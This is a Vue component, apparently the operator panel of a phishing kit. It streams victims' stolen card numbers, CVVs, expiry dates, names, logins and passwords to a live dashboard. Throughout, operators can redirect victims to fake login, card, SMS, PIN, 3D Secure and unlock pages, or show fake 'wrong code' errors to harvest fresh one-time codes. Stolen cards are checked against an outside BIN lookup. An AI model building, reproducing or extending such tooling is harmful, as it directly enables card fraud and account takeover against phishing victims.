<template>
  <div class="nx-monitor-v3 modern-compact-ui">
    <header class="monitor-header">
      <div class="header-left">
        <div class="brand">控制台 <span class="version">V3.0</span></div>
        <div class="stat-group">
          <div class="stat-item" :class="isWsConnected ? 'online' : 'offline'">
            <span class="dot"></span> {{ isWsConnected ? '实时连接中' : '连接已断开' }}
          </div>
          <div class="stat-item">
            <i class="el-icon-monitor"></i> 活跃终端: <span class="highlight">{{ onlineCount }}</span>
          </div>
        </div>
      </div>
      <div class="header-right">
        <el-button size="mini" type="danger" icon="el-icon-delete" @click="handleDeleteOfflineData">清理冗余</el-button>
        <el-divider direction="vertical"></el-divider>
        <i class="el-icon-refresh action-icon" @click="handleRefresh"></i>
        <i class="el-icon-full-screen action-icon" @click="toggleFullScreen"></i>
      </div>
    </header>

    <main class="monitor-body">
      <transition-group name="staggered-list" tag="div" class="user-grid">
        <div v-for="user in userList" :key="user.sessionId" class="compact-card list-complete-item">
          <div class="col-meta">
            <div class="meta-id">
              <span class="label">编号:</span>
              <span class="val">{{ user.sessionId.split('-')[1] || user.sessionId.slice(-4) }}</span>
            </div>
            <div class="meta-time">{{ user.relativeTime || '刚刚' }}前</div>
          </div>

          <div class="col-content">
            <div class="row-top">
              <div
                class="card-type-tag"
                :class="getCardTypeClass(user)"
                @click="openCardDetailDialog(user)"
              >
                <i class="el-icon-bank-card"></i>
                <span class="type-text">{{ getCardTypeText(user) }}</span>
              </div>
              <div
                class="pill business-pill clickable-copy"
                @click="copyToClipboard(getCardLevel(user), '卡级')"
                title="点击复制内容"
                v-if="getCardLevel(user)"
              >
                {{ getCardLevel(user) }}
              </div>
              <div
                class="pill business-pill clickable-copy"
                @click="copyToClipboard(getCardIssuer(user), '银行名')"
                title="点击复制内容"
                v-if="getCardIssuer(user)"
              >
                {{ getCardIssuer(user) }}
              </div>
              <div class="pill ip-pill">
                <i class="el-icon-location-information"></i> {{ user.userIp }}
              </div>

              <template v-for="(val, key) in getLatestBusinessData(user)">
                <div
                  class="pill business-pill clickable-copy"
                  @click="copyToClipboard(val, translateKey(key))"
                  title="点击复制内容"
                  :key="key"
                >
                  <span class="p-key">{{ translateKey(key) }}:</span>
                  <span class="p-val">{{ val }}</span>
                  <i class="el-icon-document-copy copy-hint"></i>
                </div>
              </template>

              <div v-if="Object.keys(getLatestBusinessData(user)).length === 0" class="pill empty-pill">
                等待交互数据...
              </div>
            </div>

            <div class="row-bottom">
              <span class="current-status-tag">
                <i class="el-icon-loading" v-if="user.currentStatus && user.currentStatus.includes('填写')"></i>
                状态: {{ user.currentStatus || '待机' }}
              </span>

              <span class="path-chain">
                <template v-for="(node, idx) in user.pageLink">
                  <el-popover
                    placement="top"
                    width="300"
                    trigger="click"
                    popper-class="history-popover"
                    :key="'popover-' + idx"
                  >
                    <div class="popover-content">
                      <div class="popover-title">{{ node.page }} - 数据详情</div>
                      <div v-for="(snap, sIdx) in node.dataList" :key="sIdx" class="pop-snap-item">
                        <div class="snap-time">记录时间: {{ formatTime(snap._updateTime) }}</div>
                        <div v-for="(v, k) in filterBusinessData(snap)" :key="k" class="snap-row" @click="copyToClipboard(v, k)">
                          <span class="k">{{ translateKey(k) }}:</span>
                          <span class="v">{{ v }}</span>
                        </div>
                      </div>
                      <div v-if="node.dataList.length === 0" class="empty-text">该页面暂无具体输入记录</div>
                    </div>
                    <span slot="reference" class="path-node" :class="{'is-last': idx === user.pageLink.length - 1}">
                      {{ node.page }}({{node.dataList.length}}条数据)
                    </span>
                  </el-popover>
                  <i v-if="idx < user.pageLink.length - 1" class="el-icon-arrow-right" :key="'arrow'+idx"></i>
                </template>
              </span>
            </div>
          </div>

          <div class="col-ops">
            <div class="operation-group">
              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)" class="margin-right-10">
                <el-button-group>
                  <el-button size="mini" type="primary" icon="el-icon-position">跳转控制</el-button>
                  <el-button size="mini" type="primary" class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown">
                  <el-dropdown-item
                    v-for="opt in jumpOptions"
                    :key="opt.label"
                    :command="opt.command"
                    :divided="opt.divided"
                    :class="opt.customClass"
                  >
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>

              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)">
                <el-button-group>
                  <el-button size="mini" type="warning" plain icon="el-icon-warning-outline">拒绝/错误</el-button>
                  <el-button size="mini" type="warning" plain class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown danger-menu">
                  <el-dropdown-item
                    v-for="opt in rejectOptions"
                    :key="opt.label"
                    :command="opt.command"
                    :divided="opt.divided"
                    :class="opt.customClass"
                  >
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>
            </div>

            <div class="icon-actions">
              <i class="el-icon-time icon-btn" @click="toggleDetails(user)" title="展开/收起完整历史"></i>
              <i class="el-icon-delete icon-btn disconnect" @click="confirmDisconnect(user)" title="断开连接"></i>
            </div>
          </div>

          <el-collapse-transition>
            <div v-if="user.showDetails" class="expanded-history-panel">
              <el-timeline size="small">
                <el-timeline-item v-for="(node, nIdx) in user.pageLink" :key="nIdx" :timestamp="formatTime(node.entryTime)">
                  <div class="node-detail">
                    <span class="node-page">{{ node.page }}</span>
                    <div class="snapshot-mini-list">
                      <div v-for="(snapshot, sIdx) in node.dataList" :key="sIdx" class="mini-snapshot" v-if="hasRealData(snapshot)">
                        <span class="snap-time">[{{ formatTime(snapshot._updateTime) }}]</span>
                        <span v-for="(v, k) in filterBusinessData(snapshot)" :key="k" class="snap-kv" @click="copyToClipboard(v, k)">
                          {{ translateKey(k) }}: {{ v }}
                        </span>
                      </div>
                    </div>
                  </div>
                </el-timeline-item>
              </el-timeline>
            </div>
          </el-collapse-transition>
        </div>
      </transition-group>

      <el-empty v-if="userList.length === 0" description="等待终端接入..." :image-size="120"></el-empty>
    </main>

    <el-dialog title="终端深度画像" :visible.sync="cardDialogVisible" width="850px" custom-class="premium-dialog">
      <div v-if="activeCardData" class="premium-body">
        <div class="card-visual-section">
          <div class="real-physical-card">
            <div class="inner-shine"></div>
            <div class="card-header">
              <div class="chip-set">
                <div class="chip-main"></div>
              </div>
              <div class="bank-logo">{{ activeCardData.brand || 'PLATINUM' }}</div>
            </div>
            <div class="card-number-display">
              {{ formatCardNumber(activeCardData.card_number) || '•••• •••• •••• ••••' }}
            </div>
            <div class="card-footer-info">
              <div class="info-block">
                <span class="label">CARD HOLDER</span>
                <span class="value">{{ activeCardData.card_holder || 'VALUED CUSTOMER' }}</span>
              </div>
              <div class="info-block">
                <span class="label">EXPIRES</span>
                <span class="value">{{ activeCardData.expiry_date || '••/••' }}</span>
              </div>
              <div class="info-block">
                <span class="label">CVV</span>
                <span class="value">{{ activeCardData.cvv || '•••' }}</span>
              </div>
            </div>
          </div>
        </div>

        <div class="device-insight-grid">
          <div class="insight-item">
            <i class="el-icon-monitor"></i>
            <div class="text">
              <p class="p-title">操作系统 / 平台</p>
              <p class="p-content">{{ activeCardData.os || 'Linux/Win' }} ({{ activeCardData.platform || 'x86_64' }})</p>
            </div>
          </div>
          <div class="insight-item">
            <i class="el-icon-view"></i>
            <div class="text">
              <p class="p-title">浏览器 / 分辨率</p>
              <p class="p-content">{{ activeCardData.browser || 'Chrome' }} / {{ activeCardData.resolution || '1920x1080' }}</p>
            </div>
          </div>
          <div class="insight-item">
            <i class="el-icon-location-outline"></i>
            <div class="text">
              <p class="p-title">语言 / 时区</p>
              <p class="p-content">{{ activeCardData.language || 'zh-CN' }} / UTC+8</p>
            </div>
          </div>
        </div>

        <div class="bin-data-table">
          <div class="bin-row">
            <span>卡片级别: <b class="high">{{ activeCardData.level || '未知' }}</b></span>
            <span>卡种: <b>{{ activeCardData.type || '未知' }}</b></span>
            <span>发卡行: <b>{{ activeCardData.issuer || '未知' }}</b></span>
          </div>
          <div class="bin-action">
            <el-button type="text" icon="el-icon-link" @click="goToBinChecker(activeCardData.bin)">
              点击校验 BIN 数据库 ({{ activeCardData.bin || '无' }})
            </el-button>
          </div>
        </div>
      </div>
      <div v-else class="empty-dialog-content">暂无终端详情数据</div>
    </el-dialog>

    <el-dialog title="远程URL指派" :visible.sync="redirectDialogVisible" width="380px">
      <el-form label-position="top">
        <el-form-item label="请输入目标页面路径">
          <el-input v-model="redirectUrl" placeholder="/login_auth.html" clearable>
            <template slot="prepend">URL</template>
          </el-input>
        </el-form-item>
      </el-form>
      <div slot="footer">
        <el-button size="small" @click="redirectDialogVisible = false">取消</el-button>
        <el-button size="small" type="primary" @click="executeRedirect">确认跳转</el-button>
      </div>
    </el-dialog>
  </div>
</template>

<script>
import SockJS from 'sockjs-client';
import Stomp from 'stompjs';

export default {
  name: 'TrackerMonitorV3',
  data() {
    return {
      userList: [],
      isWsConnected: false,
      stompClient: null,
      onlineCount: 0,
      redirectDialogVisible: false,
      redirectUrl: '',
      activeUser: null,
      timer: null,
      cardDialogVisible: false,
      activeCardData: null,
      jumpOptions: [
        { label: '登录页', command: 'to_login', icon: 'el-icon-user' },
        { label: '账单页/信息页', command: 'to_billing', icon: 'el-icon-bank-card' },
        { label: '填卡页', command: 'to_card', icon: 'el-icon-edit-outline' },
        { label: '验证码验证', command: 'to_sms', icon: 'el-icon-message' },
        { label: '登录验证码验证', command: 'to_login_sms', icon: 'el-icon-mobile-phone' },
        { label: 'APP验证', command: 'to_app', icon: 'el-icon-set-up' },
        { label: 'PING验证', command: 'to_pin', icon: 'el-icon-cpu' },
        { label: '运通CVV验证', command: 'to_amex', icon: 'el-icon-key' },
        { label: '拨号验证', command: 'to_call', icon: 'el-icon-phone-outline' },
        { label: '3D Secure验证', command: 'to_3d', icon: 'el-icon-lock' },
        { label: '解除使用限制页', command: 'to_unlock', icon: 'el-icon-unlock' },
        { label: '跳转完成', command: 'to_success', icon: 'el-icon-circle-check', customClass: 'text-success' },
        { label: '手动输入URL', command: 'Redirect', icon: 'el-icon-link', divided: true }
      ],
      rejectOptions: [
        { label: '账号密码错误', command: 'err_login', icon: 'el-icon-circle-close' },
        { label: '拒绝卡号', command: 'err_card', icon: 'el-icon-warning' },
        { label: '验证码错误', command: 'err_sms', icon: 'el-icon-chat-dot-square' },
        { label: '登录验证码错误', command: 'err_login_sms', icon: 'el-icon-error', divided: true },
        { label: 'APP认证失败', command: 'err_app', icon: 'el-icon-remove-outline' },
        { label: 'PIN码错误', command: 'err_pin', icon: 'el-icon-monitor' },
        { label: '运通AMEX码错误', command: 'err_amex', icon: 'el-icon-key' },
        { label: '拨号认证错误', command: 'err_call', icon: 'el-icon-phone' },
        { label: '3D Secure验证错误', command: 'err_3d', icon: 'el-icon-circle-close' },
        { label: '解除使用限制错误', command: 'err_unlock', icon: 'el-icon-warning-outline' },
        { label: '强制切断连接', command: 'disconnect', icon: 'el-icon-switch-button', customClass: 'text-danger', divided: true }
      ]
    };
  },
  created() {
    this.initWebSocket();
    this.startTimeTick();
  },
  beforeDestroy() {
    this.timer && clearInterval(this.timer);
    this.stompClient && this.stompClient.disconnect();
  },
  methods: {
    // 时间戳更新，显示相对时间
    startTimeTick() {
      this.timer = setInterval(() => {
        const now = new Date().getTime();
        this.userList.forEach(user => {
          if (!user.updateTime) return;
          const diff = Math.floor((now - new Date(user.updateTime).getTime()) / 1000);
          let display = '';
          if (diff < 60) display = `${diff}秒`;
          else if (diff < 3600) display = `${Math.floor(diff / 60)}分钟`;
          else if (diff < 86400) display = `${Math.floor(diff / 3600)}小时`;
          else display = `${Math.floor(diff / 86400)}天`;
          this.$set(user, 'relativeTime', display);
        });
      }, 1000);
    },

    // 复制到剪贴板
    copyToClipboard(text, label) {
      if (!text) return this.$message.warning(`暂无${label}可复制`);
      try {
        navigator.clipboard.writeText(text).then(() => {
          this.$message({ message: `${label} 已成功复制到剪贴板`, type: 'success', duration: 1500 });
        });
      } catch (e) {
        // 兼容低版本浏览器
        const input = document.createElement('textarea');
        input.value = text;
        document.body.appendChild(input);
        input.select();
        document.execCommand('copy');
        document.body.removeChild(input);
        this.$message({ message: `${label} 已成功复制到剪贴板`, type: 'success', duration: 1500 });
      }
    },

    // 初始化WebSocket连接
    initWebSocket() {
      const adminId = 'ADM-' + Math.random().toString(36).substr(2, 4).toUpperCase();
      const socketUrl = 'http://localhost:8080/ws/tracker?session-id=' + adminId;
      const socket = new SockJS(socketUrl);
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;

      this.stompClient.connect({ 'session-id': adminId }, () => {
        this.isWsConnected = true;
        this.stompClient.subscribe('/topic/updates', (msg) => this.updateUserList(JSON.parse(msg.body)));
        this.stompClient.subscribe('/topic/online_stats', (msg) => {
          this.onlineCount = JSON.parse(msg.body).frontOnline || 0;
        });
        this.stompClient.send("/app/request_history", {}, "{}");
        this.stompClient.send("/app/request_online_stats", {}, "{}");
      }, () => {
        this.isWsConnected = false;
        setTimeout(() => this.initWebSocket(), 5000);
      });
    },

    // 更新用户列表
    updateUserList(data) {
      const sid = data.sessionId || data.session_id;
      if (data.event === 'Offline') {
        this.userList = this.userList.filter(u => u.sessionId !== sid);
        return;
      }

      const index = this.userList.findIndex(u => u.sessionId === sid);
      const showDetails = index > -1 ? this.userList[index].showDetails : false;
      const cardData = data.businessPreview || {};
      const binDetail = cardData.binDetail ? (typeof cardData.binDetail === 'string' ? JSON.parse(cardData.binDetail) : cardData.binDetail) : {};
      // 获取设备详情
      const deviceDetails = this.getDeviceDetails(data.userAgent || '');

      const updatedUser = {
        ...JSON.parse(JSON.stringify(data)),
        sessionId: sid,
        showDetails,
        cardInfo: {
          card_number: cardData.card_number,
          type: binDetail.type,
          level: binDetail.level,
          brand: binDetail.brand,
          bin: cardData.bin,
          issuer: binDetail.issuer?.name,
          card_holder: cardData.card_holder,
          cvv: cardData.cvv,
          expiry_date: cardData.expiry_date,
          ...deviceDetails
        }
      };

      if (index > -1) {
        this.userList.splice(index, 1, updatedUser);
      } else {
        this.userList.unshift(updatedUser);
      }
    },

    // 获取最新业务数据
    getLatestBusinessData(user) {
      const result = {};
      if (user.businessPreview) return user.businessPreview;
      if (!user.pageLink) return result;

      [...user.pageLink].reverse().forEach(node => {
        if (node.dataList) {
          [...node.dataList].reverse().forEach(snap => {
            Object.keys(snap).forEach(key => {
              if (!key.startsWith('_') && !result[key] && snap[key]) {
                result[key] = snap[key];
              }
            });
          });
        }
      });
      return result;
    },

    // 字段翻译
    translateKey(key) {
      const maps = {
        'username': '用户名',
        'password': '密码',
        'card_number': '卡号',
        'cvv': 'CVV',
        'expiry_date': '有效期',
        'phone': '手机'
      };
      return maps[key] || key;
    },

    // 展开/收起历史详情
    toggleDetails(user) {
      this.$set(user, 'showDetails', !user.showDetails);
    },

    // 处理下拉框指令
    handleCommand(cmd, user) {
      if (cmd === 'Redirect') {
        this.$prompt('请输入跳转目标 URL', '手动跳转', {
          confirmButtonText: '执行跳转',
          cancelButtonText: '取消'
        }).then(({ value }) => {
          this.sendRemoteCommand(user.sessionId, 'Redirect', value);
        }).catch(() => {});
      } else if (cmd === 'disconnect') {
        this.$confirm('确定切断该会话连接吗?', '警告', { type: 'error' }).then(() => {
          this.stompClient.send("/app/disconnect", {}, user.sessionId);
        }).catch(() => {});
      } else {
        this.sendRemoteCommand(user.sessionId, cmd);
      }
    },

    // 发送远程指令
    sendRemoteCommand(sessionId, command, value = null) {
      if (!this.stompClient) return;
      this.stompClient.send("/app/send_command", {}, JSON.stringify({
        session_id: sessionId,
        event: command,
        target_url: value
      }));
      this.$message.success(`指令 [${command}] 已下发`);
    },

    // 执行URL跳转
    executeRedirect() {
      if (!this.activeUser) return this.$message.warning('请选择目标终端');
      this.stompClient.send("/app/send_command", {}, JSON.stringify({
        event: 'Redirect',
        session_id: this.activeUser.sessionId,
        target_url: this.redirectUrl
      }));
      this.redirectDialogVisible = false;
      this.$message.success('指令已送达终端');
    },

    // 过滤业务数据
    filterBusinessData(snapshot) {
      const filtered = {};
      Object.keys(snapshot).forEach(key => {
        if (!key.startsWith('_')) {
          filtered[key] = snapshot[key];
        }
      });
      return filtered;
    },

    // 判断是否有真实数据
    hasRealData(snapshot) {
      return Object.keys(snapshot).some(key => !key.startsWith('_'));
    },

    // 格式化时间
    formatTime(timeStr) {
      if (!timeStr) return '--:--';
      const date = new Date(timeStr);
      return date.toTimeString().split(' ')[0];
    },

    // 跳转BIN校验页面
    goToBinChecker(bin) {
      if (!bin) {
        return this.$message.warning("暂无 BIN 号信息");
      }
      const url = `https://bincheck.io/details/${bin}`;
      window.open(url, '_blank');
    },

    // 清理离线数据
    handleDeleteOfflineData() {
      this.stompClient.send("/app/delete_offline", {}, "{}");
      this.$message.warning('正在清理全服缓存...');
    },

    // 刷新页面
    handleRefresh() {
      location.reload();
    },

    // 全屏切换
    toggleFullScreen() {
      if (!document.fullscreenElement) {
        document.documentElement.requestFullscreen().catch(err => {});
      } else {
        document.exitFullscreen().catch(err => {});
      }
    },

    // 确认断开连接
    confirmDisconnect(user) {
      this.$confirm('确定强制切断此连接？用户端将停止所有追踪。', '安全警告', { type: 'error' }).then(() => {
        this.stompClient.send("/app/disconnect", {}, user.sessionId);
      }).catch(() => {});
    },

    // 获取卡片类型样式类
    getCardTypeClass(user) {
      const cardType = user.cardInfo?.type;
      if (!user.cardInfo?.card_number) return 'empty-card';
      switch (cardType) {
        case 'CREDIT': return 'credit-card';
        case 'DEBIT': return 'debit-card';
        case 'PREPAID': return 'prepaid-card';
        default: return 'other-card';
      }
    },

    // 获取卡片类型文本
    getCardTypeText(user) {
      if (!user.cardInfo?.card_number) return '无卡信息';
      const typeMap = {
        'CREDIT': '信用卡',
        'DEBIT': '借记卡',
        'PREPAID': '预付卡'
      };
      return typeMap[user.cardInfo?.type] || user.cardInfo?.brand || '未知卡片';
    },

    // 格式化卡号
    formatCardNumber(num) {
      if (!num) return '';
      return num.replace(/\s/g, '').replace(/(\d{4})(?=\d)/g, '$1 ');
    },

    // 获取卡片级别
    getCardLevel(user) {
      return user.cardInfo?.level || '';
    },

    // 获取发卡行
    getCardIssuer(user) {
      return user.cardInfo?.issuer || '';
    },

    // 打开卡片详情弹窗
    openCardDetailDialog(user) {
      this.activeUser = user;
      this.activeCardData = user.cardInfo;
      this.cardDialogVisible = true;
    },

    // 获取设备详情
    getDeviceDetails(ua) {
      // 设备类型判断
      let deviceType = "Desktop";
      if (/Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(ua)) {
        deviceType = "Mobile/Tablet";
      }

      return {
        os: this.getOS(ua),
        browser: this.getBrowser(ua),
        resolution: `${window.screen.width}x${window.screen.height}`,
        language: navigator.language,
        platform: navigator.platform,
        deviceType: deviceType,
        ua: ua
      };
    },

    // 获取操作系统
    getOS(ua) {
      if (ua.indexOf("Win") !== -1) return "Windows";
      if (ua.indexOf("Mac") !== -1) return "MacOS";
      if (ua.indexOf("X11") !== -1) return "UNIX";
      if (ua.indexOf("Linux") !== -1) return "Linux";
      if (/iPhone|iPad|iPod/.test(ua)) return "iOS";
      if (/Android/.test(ua)) return "Android";
      return "Unknown";
    },

    // 获取浏览器（补全原代码缺失的方法）
    getBrowser(ua) {
      if (ua.indexOf("Chrome") !== -1 && ua.indexOf("Edge") === -1) return "Chrome";
      if (ua.indexOf("Firefox") !== -1) return "Firefox";
      if (ua.indexOf("Edge") !== -1) return "Edge";
      if (ua.indexOf("Safari") !== -1 && ua.indexOf("Chrome") === -1) return "Safari";
      if (ua.indexOf("IE") !== -1) return "IE";
      return "Unknown";
    }
  }
};
</script>

<style lang="scss" scoped>
.nx-monitor-v3 {
  background: #f0f2f5;
  min-height: 100vh;

  // 头部样式
  .monitor-header {
    background: #fff;
    height: 50px;
    display: flex;
    justify-content: space-between;
    align-items: center;
    padding: 0 20px;
    box-shadow: 0 1px 4px rgba(0, 0, 0, 0.1);
    position: sticky;
    top: 0;
    z-index: 100;

    .header-left {
      display: flex;
      align-items: center;
      gap: 30px;

      .brand {
        font-weight: bold;
        color: #333;

        .version {
          font-size: 10px;
          background: #eee;
          padding: 2px 5px;
          border-radius: 4px;
          margin-left: 8px;
        }
      }

      .stat-group {
        display: flex;
        gap: 15px;
        font-size: 12px;

        .dot {
          width: 8px;
          height: 8px;
          border-radius: 50%;
          background: #ff4d4f;
          display: inline-block;
          margin-right: 5px;
        }

        .online .dot {
          background: #52c41a;
          box-shadow: 0 0 5px #52c41a;
        }

        .highlight {
          font-weight: bold;
          color: #1890ff;
        }
      }
    }

    .header-right {
      .action-icon {
        margin-left: 15px;
        cursor: pointer;
        color: #999;

        &:hover {
          color: #1890ff;
        }
      }
    }
  }

  // 主体样式
  .monitor-body {
    padding: 15px;

    .user-grid {
      display: flex;
      flex-direction: column;
      gap: 8px;
    }
  }

  // 卡片样式
  .compact-card {
    background: #fff;
    border: 1px solid #e8e8e8;
    border-radius: 4px;
    display: flex;
    flex-wrap: wrap;
    padding: 10px 15px;
    align-items: center;
    transition: all 0.2s;

    &:hover {
      border-color: #1890ff;
      box-shadow: 0 4px 12px rgba(0, 0, 0, 0.05);
    }

    // 元信息列
    .col-meta {
      width: 120px;
      border-right: 1px solid #f0f0f0;

      .meta-id {
        font-size: 13px;
        color: #999;

        .val {
          font-weight: bold;
          color: #333;
          margin-left: 4px;
        }
      }

      .meta-time {
        font-size: 11px;
        color: #1890ff;
        margin-top: 5px;
        font-weight: 500;
      }
    }

    // 内容列
    .col-content {
      flex: 1;
      padding: 0 20px;
      display: flex;
      flex-direction: column;
      gap: 8px;

      .row-top {
        display: flex;
        flex-wrap: wrap;
        gap: 8px;

        // 卡片类型标签
        .card-type-tag {
          display: inline-flex;
          align-items: center;
          gap: 4px;
          padding: 2px 8px;
          border-radius: 4px;
          color: #fff;
          font-size: 12px;
          cursor: pointer;
          transition: all 0.2s;

          &:hover {
            opacity: 0.9;
            transform: scale(1.02);
          }

          .type-text {
            font-weight: 500;
          }

          // 不同状态样式
          &.empty-card {
            background: #e8e8e8;
            color: #8c8c8c;
          }

          &.credit-card {
            background: #1c232d;
          }

          &.debit-card {
            background: #2c3e50;
          }

          &.prepaid-card {
            background: #37474f;
          }

          &.other-card {
            background: #546e7a;
          }
        }

        // 通用标签样式
        .pill {
          padding: 2px 10px;
          font-size: 12px;
          border-radius: 2px;
          background: #f5f5f5;
          color: #8c8c8c;
          border: 1px solid #d9d9d9;

          &.ip-pill {
            color: #1890ff;
            border-color: #91d5ff;
            background: #e6f7ff;
          }

          &.business-pill {
            background: #fff;
            border-style: dashed;
            cursor: pointer;
            transition: all 0.2s;

            .p-key {
              color: #999;
              margin-right: 4px;
            }

            .p-val {
              font-weight: bold;
              color: #333;
            }

            .copy-hint {
              margin-left: 5px;
              font-size: 10px;
              color: #bfbfbf;
              opacity: 0;
            }

            &:hover {
              border-color: #1890ff;
              color: #1890ff;

              .copy-hint {
                opacity: 1;
              }
            }
          }

          &.empty-pill {
            color: #bfbfbf;
          }
        }
      }

      .row-bottom {
        display: flex;
        align-items: center;
        gap: 12px;
        font-size: 12px;

        .current-status-tag {
          color: #fa8c16;
          background: #fff7e6;
          padding: 1px 6px;
          border-radius: 2px;
        }

        .path-chain {
          color: #bfbfbf;
          display: flex;
          align-items: center;
          gap: 5px;

          .path-node {
            cursor: pointer;
            color: #8c8c8c;
            padding: 0 4px;
            border-radius: 2px;

            &:hover {
              color: #1890ff;
              background: #e6f7ff;
            }

            &.is-last {
              color: #333;
              font-weight: bold;
            }
          }

          i {
            font-size: 10px;
          }
        }
      }
    }

    // 操作列
    .col-ops {
      display: flex;
      align-items: center;
      gap: 10px;

      .icon-actions {
        display: flex;
        gap: 12px;
        margin-left: 10px;
        border-left: 1px solid #f0f0f0;
        padding-left: 15px;

        .icon-btn {
          font-size: 16px;
          color: #bfbfbf;
          cursor: pointer;

          &:hover {
            color: #1890ff;
          }

          &.disconnect:hover {
            color: #ff4d4f;
          }
        }
      }
    }

    // 展开的历史面板
    .expanded-history-panel {
      width: 100%;
      margin-top: 15px;
      padding-top: 15px;
      border-top: 1px solid #f0f0f0;
      background: #fafafa;
      padding: 10px;

      .node-page {
        font-weight: bold;
        color: #1890ff;
        font-size: 13px;
      }

      .snapshot-mini-list {
        margin-top: 8px;

        .mini-snapshot {
          font-size: 12px;
          margin-bottom: 5px;
          color: #666;

          .snap-time {
            color: #bbb;
            margin-right: 8px;
          }

          .snap-kv {
            background: #eee;
            padding: 2px 6px;
            border-radius: 2px;
            margin-right: 5px;
            cursor: copy;

            &:hover {
              background: #1890ff;
              color: #fff;
            }
          }
        }
      }
    }
  }
}

// 操作组样式
.operation-group {
  display: flex;
  align-items: center;

  .margin-right-10 {
    margin-right: 10px;
  }

  .el-button-group {
    display: flex;

    .el-button--mini {
      padding: 7px 12px;
      height: 28px;
    }

    .dropdown-arrow-btn {
      padding: 7px 4px;
      margin-left: -1px;
      width: 22px;
    }
  }
}

// 下拉框样式
.el-dropdown-menu.monitor-dropdown {
  margin-top: 5px !important;
  padding: 5px 0;
  border: 1px solid #ebeef5;
  box-shadow: 0 2px 12px 0 rgba(0, 0, 0, 0.1);

  .el-dropdown-menu__item {
    font-size: 12px;
    padding: 0 16px;
    line-height: 32px;
    display: flex;
    align-items: center;
    color: #606266;

    i {
      margin-right: 8px;
      font-size: 14px;
      width: 14px;
      text-align: center;
    }

    &.el-dropdown-menu__item--divided {
      margin-top: 6px;
      border-top: 1px solid #ebeef5;

      &:before {
        display: none;
      }
    }

    &.text-success {
      color: #67C23A !important;

      i {
        color: #67C23A;
      }
    }

    &.text-danger {
      color: #F56C6C !important;

      i {
        color: #F56C6C;
      }
    }

    &:not(.is-disabled):hover {
      background-color: #ecf5ff;
      color: #66b1ff;
    }
  }
}

// 终端深度画像弹窗样式
.premium-dialog {
  border-radius: 12px;
  overflow: hidden;

  .premium-body {
    padding: 10px 20px;
  }

  .empty-dialog-content {
    text-align: center;
    padding: 50px 0;
    color: #999;
    font-size: 14px;
  }

  // 黑金卡样式
  .real-physical-card {
    width: 480px;
    height: 280px;
    margin: 0 auto 30px;
    border-radius: 18px;
    background: linear-gradient(135deg, #1a1a1a 0%, #333333 50%, #111111 100%);
    position: relative;
    box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.5);
    padding: 30px;
    color: #d4af37;
    border: 1px solid rgba(255, 255, 255, 0.1);
    overflow: hidden;

    .inner-shine {
      position: absolute;
      top: -50%;
      left: -50%;
      width: 200%;
      height: 200%;
      background: linear-gradient(45deg, transparent 45%, rgba(255, 255, 255, 0.05) 50%, transparent 55%);
      animation: shine 6s infinite linear;
    }

    .chip-main {
      width: 55px;
      height: 42px;
      background: linear-gradient(135deg, #cfb53b 0%, #f9e272 50%, #b8860b 100%);
      border-radius: 8px;
      position: relative;

      &::after {
        content: '';
        position: absolute;
        top: 10%;
        left: 10%;
        right: 10%;
        bottom: 10%;
        border: 1px solid rgba(0, 0, 0, 0.1);
        border-radius: 4px;
      }
    }

    .bank-logo {
      position: absolute;
      top: 30px;
      right: 30px;
      font-size: 24px;
      font-weight: bold;
      font-style: italic;
    }

    .card-number-display {
      font-family: 'OCR A Std', 'Courier New', monospace;
      font-size: 28px;
      margin: 40px 0;
      letter-spacing: 4px;
      color: #eee;
      text-shadow: 2px 2px 2px rgba(0, 0, 0, 0.8);
    }

    .card-footer-info {
      display: flex;
      justify-content: space-between;

      .info-block {
        .label {
          display: block;
          font-size: 10px;
          color: #888;
          margin-bottom: 5px;
        }

        .value {
          font-size: 14px;
          font-weight: bold;
          color: #fff;
          letter-spacing: 1px;
        }
      }
    }
  }

  // 设备信息网格
  .device-insight-grid {
    display: grid;
    grid-template-columns: repeat(3, 1fr);
    gap: 15px;
    background: #f8f9fa;
    padding: 15px;
    border-radius: 8px;
    margin-bottom: 20px;

    .insight-item {
      display: flex;
      align-items: center;
      gap: 10px;

      i {
        font-size: 24px;
        color: #909399;
      }

      .text {
        .p-title {
          font-size: 11px;
          color: #999;
          margin: 0;
        }

        .p-content {
          font-size: 13px;
          font-weight: bold;
          color: #333;
          margin: 2px 0 0 0;
        }
      }
    }
  }

  // BIN信息样式
  .bin-data-table {
    text-align: center;

    .bin-row {
      display: flex;
      justify-content: space-around;
      font-size: 14px;
      color: #666;

      b {
        color: #333;
      }

      .high {
        color: #e6a23c;
      }
    }

    .bin-action {
      margin-top: 15px;
      border-top: 1px solid #eee;
      padding-top: 10px;
    }
  }
}

// 历史弹窗样式
.history-popover {
  padding: 0 !important;

  .popover-content {
    .popover-title {
      background: #1890ff;
      color: #fff;
      padding: 8px 12px;
      font-weight: bold;
      font-size: 13px;
    }

    .pop-snap-item {
      padding: 10px;
      border-bottom: 1px solid #f0f0f0;

      &:last-child {
        border-bottom: none;
      }

      .snap-time {
        font-size: 11px;
        color: #999;
        margin-bottom: 5px;
      }

      .snap-row {
        font-size: 12px;
        margin-bottom: 3px;
        cursor: pointer;

        .k {
          color: #666;
          margin-right: 5px;
        }

        .v {
          color: #333;
          font-weight: 500;
        }

        &:hover .v {
          color: #1890ff;
          text-decoration: underline;
        }
      }
    }

    .empty-text {
      padding: 20px;
      text-align: center;
      color: #ccc;
      font-size: 12px;
    }
  }
}

// 动画效果
@keyframes shine {
  0% {
    transform: translate(-30%, -30%);
  }

  100% {
    transform: translate(30%, 30%);
  }
}

.staggered-list-enter-active,
.staggered-list-leave-active {
  transition: all 0.5s;
}

.staggered-list-enter,
.staggered-list-leave-to {
  opacity: 0;
  transform: translateX(-30px);
}
